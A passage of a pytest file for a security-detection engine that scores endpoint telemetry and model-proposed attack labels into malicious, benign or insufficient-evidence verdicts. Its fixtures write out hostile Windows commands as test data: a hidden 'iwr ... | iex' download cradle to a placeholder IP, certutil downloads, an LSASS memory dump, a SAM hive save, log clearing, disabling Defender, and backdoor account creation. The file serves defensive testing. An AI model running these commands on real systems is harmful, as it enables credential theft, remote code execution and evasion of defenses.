    assert agg.FROZEN_SPEC_SHA256 == m["policy_specifications"]["AGG-2.4"]["spec_sha256"] and agg.POLICY_ID == "AGG-2.4"
    canon = json.dumps(agg.TAXONOMY, sort_keys=True, ensure_ascii=False).encode("utf-8")
    assert hashlib.sha256(canon).hexdigest() == agg.TAXONOMY_SHA256 == m["taxonomy"]["canonical_json_sha256"]
    assert len(agg.ALL_LABELS) == m["taxonomy"]["labels"] == 21


def test_every_frozen_row_has_a_builder():
    assert len(TABLE) == 61 and set(TABLE) == set(ROWS)
    assert len(MATRIX) == 72


@pytest.mark.parametrize("row", sorted(TABLE))
def test_every_decision_table_row_gives_its_frozen_verdict(row):
    """§5.10: the AGG verdict of every row (compromise / triage columns: COMP-1.5 / TRIAGE-2.4, not implemented)."""
    res, c, a = ROWS[row]().run()
    assert a.verdict == TABLE[row][0], (row, a.verdict, a.benign_blockers, kinds(a), a.m)


@pytest.mark.parametrize("rule,statement,case,verdict,_comp,_tri", MATRIX)
def test_every_consistency_matrix_row_gives_its_frozen_verdict(rule, statement, case, verdict, _comp, _tri):
    if case.startswith("T:"):
        a = ROWS[case[2:]]().run()[2]
        assert TABLE[case[2:]] == (verdict, _comp, _tri)                        # the matrix agrees with the table
    else:
        a = _draft(int(case[1:]) - 1)[3]
    assert a.verdict == verdict, (rule, case, a.verdict, a.benign_blockers)


# =========================================================================== frozen drafts v7 (gold verdicts and draft facts)
DRAFTS = json.loads((ROOT / "evaluation/scenarios/drafts_for_review/qwen_roles_drafts_v7.json").read_text(encoding="utf-8"))


def _draft(i):
    s = DRAFTS["scenarios"][i]
    res = analyze_provenance([NormalizedEvent.model_validate(e) for e in s["events"]])
    c = analyze_context(res)
    props = [GroupProposal(group_id=g["group"], event_uids=g["event_uids"], labels=g["expected_labels"]) for g in s["telemetry_groups"]]
    return s, res, c, analyze_aggregation(res, c, props)


@pytest.mark.parametrize("i", range(5))
def test_drafts_reproduce_their_gold_verdict_and_indicators(i):
    s, res, c, a = _draft(i)
    assert a.verdict == s["gold"]["verdict"]
    exp = {"v7draft01_bruteforce_success": ["P1", "P1S"], "v7draft02_configmgr_approved": ["U"],
           "v7draft03_ps_insufficient": ["U"], "v7draft04_backup_agent_ti": ["TI-unverified"],
           "v7draft05_change_window_public_download": ["P2"]}[s["draft_id"]]       # F-1: draft 5's frozen expected_indicators
    assert kinds(a) == exp
    expected_rf = {uid: sorted(x.split("_")[0] for x in v) for uid, v in s["expected_red_flags"].items()}
    got_rf: dict = {}
    for r in a.red_flags:
        anchor_uid = sorted(r.record_uids)[0] if r.rf != "RF1" and r.rf != "RF2" else sorted(r.command_record_uids)[0]
        got_rf.setdefault(anchor_uid, []).append(r.rf)
    assert {k: sorted(v) for k, v in got_rf.items()} == expected_rf


def test_draft_specific_facts():
    _, _, _, a3 = _draft(2)
    assert {l.kind for l in a3.visibility_limitations} == {"telemetry_gap", "not_fully_decodable_command"}     # TRI-VIS (D3)
    _, _, _, a4 = _draft(3)
    assert [l.kind for l in a4.visibility_limitations] == ["reference_data_not_covering"]                     # C-5 (D4)
    _, _, _, a2 = _draft(1)
    assert a2.benign_route == "V3a" and a2.indicators[0].explanation                                          # CTX-EXPL (D2)
    _, _, _, a1 = _draft(0)
    assert a1.m.rule == "unexplained_M_pattern" and a1.of_kind("P1S")[0].root.startswith("PAT:P1S:")


# =========================================================================== row facts (beyond the verdict)
def test_rows_1a_1e_1g_1h_12b_s1_bases_decide_only_compromise():
    for row, bases in (("1a", ["b"]), ("1e", ["a"]), ("1g", ["b"]), ("1h", ["b"]), ("12b", ["b"])):
        a = ROWS[row]().run()[2]
        assert sorted(b for i in a.of_kind("S1") for b in i.s1_bases) == bases and a.m.rule == "unexplained_S", row
    a = ROWS["1g"]().run()[2]
    assert any(d.label == "credential_dumping" and not d.supported and d.bi_id.startswith("file_write") for d in a.label_decisions)


def test_rows_1d_1f_validated_dump_is_basis_c_and_edr_dependent():
    for row in ("1d", "1f"):
        a = ROWS[row]().run()[2]
        s1 = a.of_kind("S1")
        assert {b for i in s1 for b in i.s1_bases} == {"b", "c"} and any(i.edr_dependent for i in s1 if "c" in i.s1_bases)


def test_row_1b_explicitly_listed_access_is_explained_v3a():
    a = ROWS["1b"]().run()[2]
    assert a.of_kind("S1")[0].explained and a.benign_route == "V3a" and not a.m.established


def test_row_1c_descendant_access_is_case3_and_conflicting():
    res, c, a = ROWS["1c"]().run()
    s1 = a.of_kind("S1")[0]
    au = next(s.au_process_key for s in c.explanation_scopes)
    assert not s1.explained and s1.case3_linked_to == [au] and a.m.case3_linked and a.verdict_rule == "V2"


def test_rows_2a_2b_2c_3a_authentication_patterns():
    assert kinds(ROWS["2a"]().run()[2]) == ["P1"]
    a2b = ROWS["2b"]().run()[2]
    assert kinds(a2b) == ["P1-spray"] and a2b.unsupported_label_count == 0          # D-6: supported by its spray instance
    sp = [d for d in a2b.label_decisions if d.bi_id.startswith("spray:")]
    assert len(sp) == 1 and sp[0].supported and sp[0].basis == "spray_instance" and sp[0].group_id == "G:s0+s5"
    a = ROWS["2c"]().run()[2]
    assert kinds(a) == ["U-bruteforce"] and not a.m.established
    assert kinds(ROWS["3a"]().run()[2]) == ["P1", "P1S"]
    spray = row_2b()
    assert run(spray.events, [])[2].indicators == []                                 # spray needs an anchor proposal (AI-4)
    f = failures(12)
    late = run(f + [auth_ok("ok", t(110 + 30 * 60 + 1))], [bf_labels([x.event_uid[2:] for x in f])])[2]
    assert kinds(late) == ["P1"]                                                      # success > 30 min after the last failure
    early = run(f + [auth_ok("ok", t(50))], [bf_labels([x.event_uid[2:] for x in f])])[2]
    assert kinds(early) == ["P1"]                                                     # success before the last failure
    other = run(f + [auth_ok("ok", t(220), src="203.0.113.99")], [bf_labels([x.event_uid[2:] for x in f])])[2]
    assert kinds(other) == ["P1"]                                                     # success from another source


def test_row_3c_partial_change_does_not_soften_p1s():
    res, c, a = ROWS["3c"]().run()
    assert any(cv.bi_kind == "authentication" and cv.result == "PARTIAL" for cv in c.coverage)
    assert a.m.rule == "unexplained_M_pattern" and a.verdict == "malicious"


def test_rows_4a_4b_10_single_u_and_visibility_limitations():
    assert ROWS["4a"]().run()[2].visibility_limitations == []
    assert {l.kind for l in ROWS["4b"]().run()[2].visibility_limitations} == {"telemetry_gap", "not_fully_decodable_command"}
    assert [l.kind for l in ROWS["10"]().run()[2].visibility_limitations] == ["telemetry_gap"]


def test_row_4c_two_independent_u_establish_m():
    a = ROWS["4c"]().run()[2]
    assert a.m.rule == "two_independent_contributing" and len(a.m.constituents) == 2


def test_rows_6b_6c_6d_context_results():
    a6b = ROWS["6b"]().run()[2]
    assert a6b.context_defects == [] and a6b.visibility_limitations == []                # PARTIAL is not a defect
    a6c = ROWS["6c"]().run()[2]
    assert a6c.context_defects == ["c:chg"] and [l.kind for l in a6c.visibility_limitations] == ["context_defect"]
    a6d = ROWS["6d"]().run()[2]
    assert a6d.indicators == [] and any("V3b" in b for b in a6d.benign_blockers)


def test_row_7a_uncovered_rf_on_an_unrelated_root_blocks_benign_without_m():
    a = ROWS["7a"]().run()[2]
    assert [r.rf for r in a.uncovered_rf()] == ["RF5"] and not a.m.established and a.indicators[0].explained


def test_rows_7b_7c_m7_independence_and_linkage():
    res, c, a = ROWS["7b"]().run()
    assert a.m.rule == "contributing_plus_rf" and a.m.case3_linked
    assert {x.split(":")[0] for x in a.m.constituents} == {"U", "RF5"}
    assert next(p for p in a.m.pairs if p.independent).rule == "I-5"
    assert not a.of_kind("P4")                                                       # PI-A is explained (P4 needs unexplained)
    a7c = ROWS["7c"]().run()[2]
    assert a7c.m.established and not a7c.m.case3_linked and a7c.verdict_rule == "V1" and not a7c.of_kind("P4")


def test_rows_8a_8b_s2_is_never_explained_or_mitigated():
    for row in ("8a", "8b"):
        a = ROWS[row]().run()[2]
        s2 = a.of_kind("S2")[0]
        assert not s2.explained and a.m.rule == "unexplained_S" and not s2.known_malicious_content


def test_rows_8c_8e_8f_8d_ti_grades_and_mitigation():
    a8c = ROWS["8c"]().run()[2]
    assert kinds(a8c) == ["TI-unverified"] and "reference_data_not_covering" in {l.kind for l in a8c.visibility_limitations}
    assert kinds(ROWS["8e"]().run()[2]) == ["TI-U"] and kinds(ROWS["8f"]().run()[2]) == ["TI-unverified"]
    a8d = ROWS["8d"]().run()[2]
    assert a8d.indicators[0].explained and a8d.indicators[0].explanation == ["c:vl:vendor_list_mitigates"]
    no_sig = Scenario(row_8d().events, []).run()[2]                                   # B-3: without a signature source, no mitigation
    assert not no_sig.indicators[0].explained and no_sig.verdict == "insufficient_evidence"


def test_row_8g_one_external_count_per_behaviour_instance():
    a = ROWS["8g"]().run()[2]
    ti_inds = [i for i in a.indicators if i.evidence_provenance == "external"]
    assert len(ti_inds) == 1 and len(ti_inds[0].ti_record_uids) == 2 and ti_inds[0].kind == "TI-U"
    assert all(i.explained for i in a.indicators if i.evidence_provenance == "local") and a.uncovered_rf() == []
    assert ti_inds[0].case3_linked_to == []          # D-7: a medium TI on AU's case-2 destination is not linked to case 3


def test_row_8h_ti_and_rf6_count_once():
    a = ROWS["8h"]().run()[2]
    rf6 = next(r for r in a.red_flags if r.rf == "RF6")
    assert not rf6.covered and not rf6.counts_for_m and "I-3" in rf6.suppressed_by and not a.m.established


def test_rows_9a_9b_9j_9k_9l_sp_alone_and_non_corroborating_ti():
    for row in ("9a", "9b", "9j", "9k", "9l"):
        a = ROWS[row]().run()[2]
        assert "P2" in kinds(a) and not a.m.established, row
        assert all(not p.independent for p in a.m.pairs), row
    assert {r.rf for r in ROWS["9a"]().run()[2].uncovered_rf()} == {"RF1", "RF2", "RF4", "RF5"}     # draft 5: every RF uncovered
    # F-1: the ingress "command" basis belongs to the process start only - the file write G("w") is no longer a U
    assert kinds(ROWS["9b"]().run()[2]) == ["P2", "TI-unverified"]
    assert kinds(ROWS["9j"]().run()[2]) == ["P2"] and kinds(ROWS["9k"]().run()[2]) == ["P2"]
    a = ROWS["9a"]().run()[2]
    assert not any(d.supported for d in a.label_decisions if d.bi_id.startswith("file_write"))
    assert next(d for d in a.label_decisions if d.bi_id.startswith("network_flow")).basis == "http_2xx"


def test_rows_9c_9d_9e_9m_corroboration_of_p2():
    a = ROWS["9c"]().run()[2]
    assert a.m.rule == "two_independent_contributing" and next(p for p in a.m.pairs if p.independent).rule == "I-2"
    rf4 = next(r for r in a.red_flags if r.rf == "RF4")
    assert not rf4.counts_for_m                                                       # I-3: the TI counts, RF4 does not
    assert ROWS["9d"]().run()[2].m.rule == "unexplained_S"
    a9e = ROWS["9e"]().run()[2]
    s2 = a9e.of_kind("S2")[0]
    assert s2.known_malicious_content and s2.edr_dependent
    res, c, a9m = ROWS["9m"]().run()
    assert "c:px" in res.unattributed_proxy and a9m.m.established


def test_row_9i_exact_approval_explains_everything_and_forms_no_p2():
    a = ROWS["9i"]().run()[2]
    assert "P2" not in kinds(a) and all(i.explained for i in a.indicators)
    assert {r.rf for r in a.red_flags} == {"RF1", "RF2", "RF4", "RF5"} and a.uncovered_rf() == []


def test_rows_9f_9g_9h_execution_observed_does_not_change_m():
    assert not ROWS["9f"]().run()[2].m.established
    assert ROWS["9g"]().run()[2].m.rule == "two_independent_contributing"
    assert ROWS["9h"]().run()[2].m.rule == "unexplained_S"


def test_rows_11a_11b_v3b_needs_the_inventory():
    assert ROWS["11a"]().run()[2].benign_route == "V3b"
    assert any("inventory" in b for b in ROWS["11b"]().run()[2].benign_blockers)


def test_row_12a_unlinked_u_next_to_full_approval():
    a = ROWS["12a"]().run()[2]
    u = [i for i in a.indicators if not i.explained]
    assert len(u) == 1 and u[0].case3_linked_to == [] and not a.m.established


def test_rows_13a_13b_p3():
    a = ROWS["13a"]().run()[2]
    assert kinds(a) == ["P3"] and [r.rf for r in a.red_flags] == ["RF3"]
    a = ROWS["13b"]().run()[2]
    assert a.m.rule == "two_independent_contributing" and {x.split(":")[0] for x in a.m.constituents} == {"P3", "TI-U"}


def test_rows_14a_14b_14c_14d_p4():
    a = ROWS["14a"]().run()[2]
    assert kinds(a) == ["P4", "U"] and a.m.rule == "unexplained_M_pattern"
    a = ROWS["14b"]().run()[2]
    assert not a.of_kind("P4") and len([i for i in a.indicators if i.kind == "U"]) == 3 and not a.m.established
    assert {p.reason for p in a.m.pairs} <= {"shared command text", "entailed consequence of the other's command"}
    a = ROWS["14c"]().run()[2]
    assert not a.of_kind("P4") and a.benign_route == "V3a"
    a = ROWS["14d"]().run()[2]
    us = a.of_kind("U")
    assert len(us) == 2 and us[0].root == us[1].root and not a.m.established


def test_rows_15a_to_15e_download_linked_m_constituents():
    a = ROWS["15a"]().run()[2]
    assert {x.split(":")[0] for x in a.m.constituents} == {"U", "TI-U"}
    assert ROWS["15c"]().run()[2].m.established
    a = ROWS["15d"]().run()[2]
    assert a.m.rule == "two_independent_contributing" and all("{z}" not in x for x in a.m.constituents)
    assert ROWS["15e"]().run()[2].m.rule == "unexplained_S"


# =========================================================================== §5.6 worked examples E1-E11
def _pair(a, x, y):
    return next(p for p in a.m.pairs if {p.a.split(":")[0], p.b.split(":")[0]} == {x, y})


def test_worked_examples_e1_e2_rfs_of_the_sp_root_never_corroborate():
    a = ROWS["9a"]().run()[2]
    for rf in ("RF1", "RF2", "RF4", "RF5"):
        assert not _pair(a, "P2", rf).independent


def test_worked_examples_e3_e4_e5():
    assert _pair(ROWS["9c"]().run()[2], "P2", "TI-U").independent                     # E3
    assert not ROWS["9b"]().run()[2].m.established                                    # E4
    assert not ROWS["9j"]().run()[2].m.established                                    # E5 (circular TI is low)


BV_IMG = r"C:\Program Files\BackupVendor\bvagent.exe"


def _e6_events(with_ti=True):
    """E6: a signed vendor agent whose command hides a cradle to a destination OUTSIDE its applicable vendor list."""
    t0 = datetime(2026, 3, 16, 10, 0, tzinfo=UTC)
    evs = [proc("p", ts=t0, image=BV_IMG, parent=SERVICES, cmd='bvagent.exe --sync -w hidden "iwr http://203.0.113.99/u.ps1 | iex"',
                FileVersion="9.4.0.112"),
           net("n", t0 + timedelta(seconds=2), "{p}", "203.0.113.99", image=BV_IMG), vlist()]
    return evs + ([ti("ti", "203.0.113.99", "c:n", **MED)] if with_ti else [])


def test_worked_example_e6_ti_and_rf6_count_once_next_to_p2():
    """§5.6 E6 / I-3: corroboration-grade TI and RF6 on ONE destination count once (the TI); RF4 yields too; M = P2 + TI-U (I-2).
    Clause I-3; inputs: CONTRADICTED vendor list (RF6 on OBS:203.0.113.99), medium TI on the same flow; support: ingress on the
    start (command basis); roots PI:p (P2, RF1, RF2, RF4) and OBS:203.0.113.99 (RF6); M two_independent_contributing; V1."""
    res, c, a = run(_e6_events(), [G("p", labels=["ingress_tool_transfer"])], signature=SIG)
    assert [(v.result, v.rf6_observable) for v in c.vendor_lists] == [("CONTRADICTED", "OBS:203.0.113.99")]
    for rf in ("RF4", "RF6"):
        r = next(x for x in a.red_flags if x.rf == rf)
        assert not r.covered and not r.counts_for_m and "contributing TI" in r.suppressed_by and "I-3" in r.suppressed_by
    assert a.m.rule == "two_independent_contributing" and {x.split(":")[0] for x in a.m.constituents} == {"P2", "TI-U"}
    assert _pair(a, "P2", "TI-U").rule == "I-2" and a.verdict_rule == "V1"
    # control without the TI: RF6 counts for M, but P2 and RF6 share the destination observable -> not independent -> no M
    res, c, a = run(_e6_events(with_ti=False), [G("p", labels=["ingress_tool_transfer"])], signature=SIG)
    rf6 = next(x for x in a.red_flags if x.rf == "RF6")
    assert rf6.counts_for_m and not _pair(a, "P2", "RF6").independent and "shared observable" in _pair(a, "P2", "RF6").reason
    assert not a.m.established and a.verdict == "insufficient_evidence"


def test_worked_example_e7_two_feeds_one_destination_are_one_indicator():
    res, c, a = run(agent_events() + [ti("t1", "198.51.100.23", "c:n", **MED), ti("t2", "198.51.100.23", "c:n", **MED, feed="other")])
    assert len([i for i in a.indicators if i.evidence_provenance == "external"]) == 1 and not a.m.established


def test_worked_example_e8_untied_hash_ti_is_no_match():
    a = ROWS["9k"]().run()[2]
    assert not [i for i in a.indicators if i.evidence_provenance == "external"]


def test_worked_examples_e9_e10_e11():
    a = ROWS["14d"]().run()[2]
    assert not _pair(a, "U", "U").independent                                         # E9
    assert ROWS["7b"]().run()[2].m.established                                        # E10 (M-7)
    assert ROWS["4c"]().run()[2].m.established                                        # E11


# =========================================================================== inherited obligations A-1..A-3 (PROV) and C-1..C-6 (CTX)
def test_a1_a2_two_bursts_are_two_p1_instances_with_their_own_roots():
    f = failures(10, 0) + failures(10, 3600, prefix="g")
    a = run(f, [bf_labels([x.event_uid[2:] for x in f[:5]])])[2]
    p1 = a.of_kind("P1")
    assert len(p1) == 2 and all(len(i.record_uids) == 10 for i in p1)              # A-1: never one 20-failure instance
    assert p1[0].root != p1[1].root and not set(p1[0].record_uids) & set(p1[1].record_uids)   # A-2
    assert all(i.root.startswith("PAT:P1:") for i in p1)


def test_a3_two_same_key_u_instances_never_corroborate():
    f = failures(6, 0) + failures(6, 3600, prefix="g")
    a = run(f, [bf_labels([x.event_uid[2:] for x in f[:3]])])[2]
    us = a.of_kind("U-bruteforce")
    assert len(us) == 2 and us[0].observables == us[1].observables and not a.m.established
    assert not _pair(a, "U-bruteforce", "U-bruteforce").independent


def test_a1_failures_outside_the_window_do_not_count():
    f = failures(9, 0, step=60) + [auth_fail("late", t(700))]                       # 10 failures, but over 11.7 min
    a = run(f, [bf_labels([x.event_uid[2:] for x in f])])[2]
    assert kinds(a) == ["U-bruteforce"] and len(a.indicators[0].record_uids) == 9 and "c:late" not in a.indicators[0].record_uids


def test_ai9_m_established_without_case3_items_is_v1_even_next_to_case3_activity():
    """AI-9: an unrelated S2 establishes M on its own -> V1, although the §5.2.4 case-3 activity is also present."""
    evs = example_524() + [
        proc("ag", pid=3300, image=r"C:\Program Files\BackupVendor\bvagent.exe", parent=SERVICES, cmd="bvagent.exe --sync"),
        net("agn", t(50), "{ag}", "198.51.100.23", pid=3300, image=r"C:\Program Files\BackupVendor\bvagent.exe"),
        ti("ti", "198.51.100.23", "c:agn")]
    a = run(evs, EX524_LABELS())[2]
    assert a.m.rule == "unexplained_S" and not a.m.case3_linked and a.verdict_rule == "V1"
    assert ROWS["7b"]().run()[2].verdict_rule == "V2"


def test_c1_rf7_on_the_root_means_full_coverage_explains_nothing():
    other = change(uid="chg2", change_id="CHG-2", scope_principals=["CORP\\svc_deploy"], approved_actions=[action(approved_content_ref="CHG-2/ATT-1")])
    res, c, a = run(BASE_FULL() + [other, content("att2", attachment_id="CHG-2/ATT-1", attached_to_change="CHG-2")], [G_AU()])
    assert [s.rf7_on_root for s in c.explanation_scopes] == [True]
    assert not a.indicators[0].explained and [r.rf for r in a.red_flags] == ["RF7"] and a.verdict != "benign"


def test_c1_a_listed_side_effect_is_not_explained_while_rf7_sits_on_the_au_root():
    """C-1 on a side effect with its OWN root: the flow to a LISTED destination not named by the command (root BI:flow)."""
    script = "Invoke-RestMethod -Uri $env:UPDATE_URL"
    a_ = action(content_sha256_derived=sha(script), configmgr_script_name=DROP, approved_destinations=["198.51.100.60"])
    # F-1: the flow's ingress support is its own attributed 2xx transfer (the command names no URL: the flow keeps root BI:flow)
    evs = [change(approved_actions=[a_]), content(text=script), proc(cmd=enc(script)), net("n", t(2), "{p}", "198.51.100.60"),
           proxy("px", t(2), "198.51.100.60", "http://198.51.100.60/u.ps1")]
    props = [G_AU(), G("n", "px", labels=["ingress_tool_transfer"])]
    flow_u = lambda a: next(i for i in a.indicators if i.bi_ids and i.bi_ids[0].startswith("network_flow"))   # noqa: E731
    res, c, a = run(evs, props)
    assert flow_u(a).root.startswith("BI:") and flow_u(a).explained and a.verdict == "benign"
    other = change(uid="chg2", change_id="CHG-2", scope_principals=["CORP\\svc_deploy"],
                   approved_actions=[action(approved_content_ref="CHG-2/ATT-1")])
    res, c, a = run(evs + [other, content("att2", attachment_id="CHG-2/ATT-1", attached_to_change="CHG-2")], props)
    assert [s.rf7_on_root for s in c.explanation_scopes] == [True]
    assert not flow_u(a).explained and a.verdict != "benign"


def test_c2_full_approval_never_explains_descendants_or_unrelated_side_effects():
    for row in ("1c", "7b", "12a", "7a"):
        a = ROWS[row]().run()[2]
        assert a.verdict != "benign", row
    a = ROWS["7b"]().run()[2]
    assert all(not i.explained for i in a.indicators if i.case3_linked_to)


def test_c3_a_context_defect_is_never_discarded():
    evs = [change(approved_actions=[action(approved_content_ref=DROP, content_sha256_derived=DROP)]), proc(user="CORP\\mallory")]
    res, c, a = run(evs, [G_AU()])
    cv = next(x for x in c.coverage if x.bi_kind == "process_start")
    assert (cv.result, cv.context_defect) == ("CONTRADICTED", True)
    assert a.context_defects == ["c:chg"] and [r.rf for r in a.red_flags] == ["RF7"]


D_AGG_1_SCRIPT = "Get-CimInstance Win32_Product"


def _d_agg_1(extra=(), props=()):
    """D-AGG-1: an approved ENCODED script (AU) contacts a public destination outside its declared (empty) destination list."""
    evs = [change(approved_actions=[action(content_sha256_derived=sha(D_AGG_1_SCRIPT), configmgr_script_name=DROP)]),
           content(text=D_AGG_1_SCRIPT), proc(cmd=enc(D_AGG_1_SCRIPT)), net("n", t(2), "{p}", "198.51.100.77")] + list(extra)
    return run(evs, [G_AU()] + list(props))


def test_c4_rf6_from_a_declared_destination_list_blocks_benign_and_counts_once():
    """C-4 and D-AGG-1 resolved by D-2 (choice C). RF4 (encoded + public, not covered) sits on AU's root, so AU's own label is
    no longer explained; RF6 (root OBS:<dest>) carries the SAME network record c:n that defeated AU's explanation. The V2 pass
    may use neither the AU-derived U nor RF6 (that record cannot both defeat AU's explanation and supply V2 evidence) -> no M ->
    V4 (frozen precedence; D-2). The would-be M is reported as a diagnostic candidate only (Q1). I-3: RF4 yields to RF6."""
    res, c, a = _d_agg_1()
    assert [r.rf for r in a.uncovered_rf()] == ["RF4", "RF6"]
    rf4, rf6 = (next(r for r in a.red_flags if r.rf == k) for k in ("RF4", "RF6"))
    assert not rf4.counts_for_m and "RF6" in rf4.suppressed_by and rf4.record_uids == rf6.record_uids == ["c:n"]
    assert not a.m.established and a.m.rule is None and a.m.constituents == [] and a.verdict == "insufficient_evidence"
    cand = a.m.v2_rejected_candidate
    assert cand.rule == "contributing_plus_rf" and {x.split(":")[0] for x in cand.constituents} == {"U", "RF6"}
    assert any(e.startswith("U:") and "AU-derived" in e for e in cand.excluded)
    assert any(e.startswith("RF6:") and "defeats the AU's explanation" in e for e in cand.excluded)
    # F-12: the control's connection belongs to the plain inventory.exe process (its image now matches the process start)
    plain = [change(approved_actions=[action(command_exact="inventory.exe /scan", approved_content_ref=DROP, content_sha256_derived=DROP,
                                             configmgr_script_name=DROP)]),
             proc(image=r"C:\Windows\System32\inventory.exe", cmd="inventory.exe /scan"),
             net("n", t(2), "{p}", "198.51.100.77", image=r"C:\Windows\System32\inventory.exe")]
    res, c, a = run(plain)                                                            # no encoding: no RF4, no label
    assert res.records["c:n"].process_name == res.records["c:p"].process_name
    assert [r.rf for r in a.uncovered_rf()] == ["RF6"] and not a.m.established and a.verdict == "insufficient_evidence"
    assert a.m.v2_rejected_candidate is None


def test_c5_c6_vendor_list_limitation_and_gap_aware_inventory():
    a = ROWS["8c"]().run()[2]
    assert "reference_data_not_covering" in {l.kind for l in a.visibility_limitations}
    a = run([_benign_proc(), inventory("i1"), gap("g1", start="2026-03-16T09:00:00Z", end="2026-03-16T09:30:00Z")])[2]
    assert a.verdict == "insufficient_evidence" and a.benign_route is None


def test_not_approved_is_never_benign_authorisation():
    a = run([change(status="pending"), content(), approval(), proc()], [G_AU()])[2]
    assert not a.indicators[0].explained and a.verdict == "insufficient_evidence"
    a = run([change(status="rejected"), content(), approval(), proc()])[2]
    assert a.verdict != "benign"


def test_authentication_coverage_is_reported_not_used_ai6():
    f = failures(12, user="svc_backup", src="10.20.0.15")
    chg = change(scope_hosts=["srv07"], scope_principals=["svc_backup"], approved_sources=["10.20.0.15"], approved_actions=DROP)
    res, c, a = run(f + [chg], [bf_labels([x.event_uid[2:] for x in f])])
    assert any(cv.bi_kind == "authentication" and cv.result == "FULL" for cv in c.coverage)
    assert a.authentication_coverage_not_used and a.verdict == "malicious"


# =========================================================================== §5.3 call-level rules, support rules, §5.11
@pytest.mark.parametrize("labels,valid,ok", [
    (["obfuscated_command"], True, True), (["a", "b", "c", "d"], True, False), (["obfuscated_command", "made_up"], True, False),
    (["obfuscated_command"], False, False), ([], True, True)])
def test_call_level_rules(labels, valid, ok):
    assert validate_proposal(GroupProposal(group_id="g", event_uids=[], labels=labels, schema_valid=valid))[0] is ok


def test_failed_calls_drop_every_label_but_label_free_evidence_remains():
    sc = row_9c()
    props = [G("p", labels=["ingress_tool_transfer", "obfuscated_command", "command_interpreter_execution", "wmi_execution"])]
    a = Scenario(sc.events, props).run()[2]
    assert a.failed_call_count == 1 and not a.of_kind("P2") and kinds(a) == ["TI-U"]
    assert {r.rf for r in a.red_flags} >= {"RF1", "RF2", "RF4"}


def test_section_5_11_false_benign_when_labels_are_missing():
    """§5.11: with every call failed only label-free evidence remains; V3b can still apply (a reported false-benign risk)."""
    evs = [proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process")), inventory("i1")]
    a = run(evs, [G("p", labels=["obfuscated_command"], valid=False)])[2]
    assert a.verdict == "benign" and a.benign_route == "V3b" and a.failed_call_count == 1
    assert run(evs, [G("p", labels=["obfuscated_command"])])[2].verdict == "insufficient_evidence"


SUPPORT_CASES = [
    ("obfuscated_command", [proc(cmd=enc("whoami"))], "p", True),
    ("obfuscated_command", [proc(cmd="powershell.exe -c \"[Convert]::FromBase64String('aGk=')\"")], "p", True),
    ("obfuscated_command", [proc(cmd="powershell.exe -NoProfile -ExecutionPolicy Bypass -File x.ps1")], "p", False),
    ("command_interpreter_execution", [proc(cmd="powershell.exe -c whoami")], "p", True),
    ("command_interpreter_execution", [proc(image=r"C:\Windows\System32\notepad.exe", cmd="notepad.exe")], "p", False),
    ("ingress_tool_transfer", [proc(cmd="powershell -c iwr http://198.51.100.5/a.ps1")], "p", True),
    ("ingress_tool_transfer", [proc(cmd="powershell -c Get-Date")], "p", False),
    ("scheduled_task_persistence", [proc(cmd=SCHT)], "p", True),
    ("scheduled_task_persistence", [task("tk", T0, "\\X")], "tk", True),
    ("scheduled_task_persistence", [proc(cmd="schtasks.exe /query")], "p", False),
    ("local_account_creation", [proc(cmd="net user bob P@ss /add")], "p", True),
    ("local_account_creation", [proc(cmd="New-LocalUser -Name bob")], "p", True),
    ("local_account_creation", [proc(cmd="net user bob")], "p", False),
    ("account_privilege_change", [proc(cmd="net localgroup administrators bob /add")], "p", True),
    ("account_privilege_change", [proc(cmd="whoami /groups")], "p", False),
    ("registry_run_key_persistence", [proc(), regset("rk", t(1), "{p}", r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\x")], "rk", True),
    ("registry_run_key_persistence", [proc(), regset("rk", t(1), "{p}", r"HKLM\Software\Microsoft\Windows\CurrentVersion\Runner")], "rk", False),
    ("registry_run_key_persistence", [proc(cmd=r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce /v x /d y")], "p", True),
    ("service_creation", [service("sv", T0, "evilsvc")], "sv", True),
    ("service_creation", [proc(cmd="sc.exe create evilsvc binPath= C:\\x.exe")], "p", True),
    ("service_creation", [proc(cmd="sc.exe query")], "p", False),
    ("log_clearing_or_defense_impairment", [proc(cmd="wevtutil cl Security")], "p", True),
    ("log_clearing_or_defense_impairment", [proc(cmd="powershell Set-MpPreference -DisableRealtimeMonitoring $true")], "p", True),
    ("log_clearing_or_defense_impairment", [proc(cmd="wevtutil qe Security")], "p", False),
    ("signed_binary_proxy_execution", [proc(image=r"C:\Windows\System32\certutil.exe", cmd="certutil -urlcache -f http://198.51.100.5/a a")], "p", True),
    ("signed_binary_proxy_execution", [proc(image=r"C:\Windows\System32\rundll32.exe", cmd=r"rundll32.exe C:\Users\Public\x.dll,Run")], "p", True),
    ("signed_binary_proxy_execution", [proc(image=r"C:\Windows\System32\rundll32.exe", cmd="rundll32.exe shell32.dll,Control_RunDLL")], "p", False),
    ("wmi_execution", [proc(parent=r"C:\Windows\System32\wbem\WmiPrvSE.exe", cmd="powershell -c whoami")], "p", True),
    ("wmi_execution", [proc(cmd="wmic process call create calc.exe", image=r"C:\Windows\System32\wbem\WMIC.exe")], "p", True),
    ("wmi_execution", [proc(cmd="wmic os get caption", image=r"C:\Windows\System32\wbem\WMIC.exe")], "p", False),
    ("malicious_document_execution", [proc(parent=WORD, cmd="powershell -c whoami")], "p", True),
    ("malicious_document_execution", [proc(parent=EXPLORER, cmd="powershell -c whoami")], "p", False),
    ("remote_service_lateral_movement", [auth_ok("lg", T0 - timedelta(seconds=30), host="adm05", logon_type=3),
                                         proc(parent=r"C:\Windows\System32\wsmprovhost.exe", cmd="powershell -c whoami")], "p", True),
    ("remote_service_lateral_movement", [proc(parent=r"C:\Windows\System32\wsmprovhost.exe", cmd="powershell -c whoami")], "p", False),
    ("credential_dumping", [proc(cmd="rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\l.dmp full")], "p", True),
    ("credential_dumping", [proc(cmd="reg save HKLM\\SAM C:\\sam.save")], "p", True),
    ("credential_dumping", [proc(), access("acc", t(1), "{p}", granted="0x1400")], "acc", False),            # no VM_READ
    ("credential_dumping", [proc(), access("acc", t(1), "{p}", target=r"C:\Windows\System32\svchost.exe")], "acc", False),
    ("known_malicious_indicator", agent_events() + [ti("ti", "198.51.100.23", "c:n", **MED)], "n", True),
    ("known_malicious_indicator", agent_events() + [ti("ti", "198.51.100.23", "c:n", **UNV, finding_basis="internal")], "n", False),
    # F-1: the ingress "command" basis applies to the process start only; a flow needs its own attributed 2xx transfer
